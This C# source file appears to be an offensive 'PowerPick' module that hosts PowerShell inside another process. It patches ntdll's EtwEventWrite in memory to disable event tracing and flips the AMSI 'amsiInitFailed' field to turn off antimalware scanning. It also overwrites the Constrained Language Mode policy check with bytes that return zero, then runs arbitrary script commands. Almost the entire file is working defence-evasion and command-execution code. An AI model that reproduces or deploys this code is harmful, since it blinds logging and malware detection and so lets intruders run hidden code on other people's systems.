using System;
using System.Collections;
using System.Reflection;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Text;

public class PowerPickBridge
{
    [DllImport("kernel32")]
    static extern bool VirtualProtect(IntPtr lpAddress, UIntPtr dwSize, uint flNewProtect, out uint lpflOldProtect);

    [DllImport("kernel32")]
    static extern IntPtr GetProcAddress(IntPtr hModule, string procName);

    [DllImport("kernel32")]
    static extern IntPtr LoadLibrary(string name);

    [DllImport("kernel32")]
    static extern IntPtr GetModuleHandle(string name);

    static object _runspace;
    static Type _psType;
    static Assembly _sma;
    static bool _initialized;
    static StringBuilder _dbg = new StringBuilder();

    static void Dbg(string msg)
    {
        _dbg.AppendLine("[DBG] " + msg);
    }

    public static string Init()
    {
        _dbg.Clear();
        if (_initialized) return "Already initialized";

        try
        {
            if (_sma == null)
            {
                Dbg("Patching ETW");
                PatchEtw();

                string[] versions = { "3.0.0.0", "1.0.0.0" };
                foreach (string ver in versions)
                {
                    try
                    {
                        _sma = Assembly.Load("System.Management.Automation, Version=" + ver +
                            ", Culture=neutral, PublicKeyToken=31bf3856ad364e35");
                        Dbg("Loaded SMA v" + ver);
                        break;
                    }
                    catch { }
                }

                if (_sma == null) return "ERROR: Failed to load SMA\n" + _dbg.ToString();

                Dbg("Bypassing AMSI (managed)");
                PatchAmsiManaged();
                Dbg("Bypassing CLM");
                BypassClm();
            }
            else
            {
                Dbg("SMA already loaded, re-applying AMSI bypass");
                PatchAmsiManaged();
            }

            Dbg("Getting types");
            Type rsFactory = _sma.GetType("System.Management.Automation.Runspaces.RunspaceFactory");
            Type issType = _sma.GetType("System.Management.Automation.Runspaces.InitialSessionState");
            Type langMode = _sma.GetType("System.Management.Automation.PSLanguageMode");
            _psType = _sma.GetType("System.Management.Automation.PowerShell");

            Dbg("rsFactory=" + (rsFactory != null) + " issType=" + (issType != null) +
                " langMode=" + (langMode != null) + " psType=" + (_psType != null));

            Dbg("Creating ISS");
            object iss = issType.GetMethod("CreateDefault", Type.EmptyTypes).Invoke(null, null);
            issType.GetProperty("LanguageMode").SetValue(iss, Enum.Parse(langMode, "FullLanguage"), null);

            Dbg("Creating Runspace");
            _runspace = rsFactory.GetMethod("CreateRunspace", new Type[] { issType }).Invoke(null, new object[] { iss });
            Dbg("Runspace type: " + _runspace.GetType().FullName);

            Type threadOptsType = _sma.GetType("System.Management.Automation.Runspaces.PSThreadOptions");
            _runspace.GetType().GetProperty("ThreadOptions").SetValue(
                _runspace, Enum.Parse(threadOptsType, "UseCurrentThread"), null);
            Dbg("ThreadOptions set to UseCurrentThread");

            Dbg("Opening Runspace");
            _runspace.GetType().GetMethod("Open", Type.EmptyTypes).Invoke(_runspace, null);

            object stateInfo = _runspace.GetType().GetProperty("RunspaceStateInfo").GetValue(_runspace, null);
            object state = stateInfo.GetType().GetProperty("State").GetValue(stateInfo, null);
            Dbg("Runspace state after Open: " + state.ToString());

            _initialized = true;
            return "PowerPick initialized\n" + _dbg.ToString();
        }
        catch (Exception ex)
        {
            return "ERROR: " + ex.Message + (ex.InnerException != null ? " -> " + ex.InnerException.Message : "") +
                "\n" + _dbg.ToString() + "\nStack: " + ex.StackTrace;
        }
    }

    public static string Run(string command)
    {
        if (!_initialized)
        {
            string initResult = Init();
            if (!_initialized) return initResult;
        }

        StringBuilder dbg = new StringBuilder();
        try
        {
            dbg.AppendLine("[DBG] Run: checking runspace state");
            object stateInfo = _runspace.GetType().GetProperty("RunspaceStateInfo").GetValue(_runspace, null);
            object rsState = stateInfo.GetType().GetProperty("State").GetValue(stateInfo, null);
            dbg.AppendLine("[DBG] Runspace state: " + rsState.ToString());

            dbg.AppendLine("[DBG] Creating PS instance");
            object ps = _psType.GetMethod("Create", Type.EmptyTypes).Invoke(null, null);
            dbg.AppendLine("[DBG] PS created: " + (ps != null));

            dbg.AppendLine("[DBG] Setting Runspace");
            _psType.GetProperty("Runspace").SetValue(ps, _runspace, null);

            dbg.AppendLine("[DBG] AddScript");
            _psType.GetMethod("AddScript", new Type[] { typeof(string) }).Invoke(ps, new object[] { command });

            dbg.AppendLine("[DBG] Finding Invoke method");
            MethodInfo invokeMethod = null;
            foreach (MethodInfo m in _psType.GetMethods())
            {
                if (m.Name == "Invoke" && !m.IsGenericMethod && m.GetParameters().Length == 0)
                {
                    invokeMethod = m;
                    break;
                }
            }
            dbg.AppendLine("[DBG] Invoke method found: " + (invokeMethod != null));

            dbg.AppendLine("[DBG] Invoking");
            object results = invokeMethod.Invoke(ps, null);
            dbg.AppendLine("[DBG] Invoke returned");

            StringBuilder sb = new StringBuilder();
            foreach (object obj in (IEnumerable)results)
            {
                if (obj != null) sb.AppendLine(obj.ToString());
            }

            object streams = _psType.GetProperty("Streams").GetValue(ps, null);
            object errors = streams.GetType().GetProperty("Error").GetValue(streams, null);
            foreach (object err in (IEnumerable)errors)
            {
                sb.AppendLine("ERROR: " + err.ToString());
            }

            ((IDisposable)ps).Dispose();
            return sb.ToString();
        }
        catch (Exception ex)
        {
            StringBuilder errSb = new StringBuilder();
            errSb.Append(dbg.ToString());
            Exception cur = ex;
            int depth = 0;
            while (cur != null)
            {
                errSb.AppendLine("[EX" + depth + "] " + cur.GetType().Name + ": " + cur.Message);
                if (cur.StackTrace != null) errSb.AppendLine(cur.StackTrace);
                cur = cur.InnerException;
                depth++;
            }
            return errSb.ToString();
        }
    }

    public static string Kill()
    {
        if (!_initialized) return "Not initialized";

        try
        {
            if (_runspace != null)
                ((IDisposable)_runspace).Dispose();
            _runspace = null;
            _initialized = false;
            return "PowerPick killed";
        }
        catch (Exception ex)
        {
            return "ERROR: " + ex.Message;
        }
    }

    static void PatchAmsiManaged()
    {
        try
        {
            Type amsiUtils = _sma.GetType("System.Management.Automation.AmsiUtils");
            if (amsiUtils == null) return;
            FieldInfo fi = amsiUtils.GetField("s_amsiInitFailed", BindingFlags.NonPublic | BindingFlags.Static);
            if (fi == null) fi = amsiUtils.GetField("amsiInitFailed", BindingFlags.NonPublic | BindingFlags.Static);
            if (fi != null) fi.SetValue(null, true);
        }
        catch { }
    }

    static void PatchEtw()
    {
        try
        {
            IntPtr hNtdll = GetModuleHandle("ntdll.dll");
            if (hNtdll == IntPtr.Zero) return;
            IntPtr pEtw = GetProcAddress(hNtdll, "EtwEventWrite");
            if (pEtw == IntPtr.Zero) return;
            uint oldProtect;
            VirtualProtect(pEtw, new UIntPtr(4), 0x40, out oldProtect);
            if (IntPtr.Size == 8)
                Marshal.Copy(new byte[] { 0xC3 }, 0, pEtw, 1);
            else
                Marshal.Copy(new byte[] { 0xC2, 0x14, 0x00 }, 0, pEtw, 3);
            VirtualProtect(pEtw, new UIntPtr(4), oldProtect, out oldProtect);
        }
        catch { }
    }

    static void BypassClm()
    {
        try
        {
            Type policyType = _sma.GetType("System.Management.Automation.Security.SystemPolicy");
            if (policyType == null) return;
            MethodInfo mi = policyType.GetMethod("GetSystemLockdownPolicy", BindingFlags.Public | BindingFlags.Static);
            if (mi == null) return;
            RuntimeMethodHandle h = mi.MethodHandle;
            RuntimeHelpers.PrepareMethod(h);
            IntPtr ptr = h.GetFunctionPointer();
            uint oldProtect;
            VirtualProtect(ptr, new UIntPtr(8), 0x40, out oldProtect);
            if (IntPtr.Size == 8)
                Marshal.Copy(new byte[] { 0x48, 0x31, 0xC0, 0xC3 }, 0, ptr, 4);
            else
                Marshal.Copy(new byte[] { 0x31, 0xC0, 0xC3 }, 0, ptr, 3);
            VirtualProtect(ptr, new UIntPtr(8), oldProtect, out oldProtect);
        }
        catch { }
    }
}
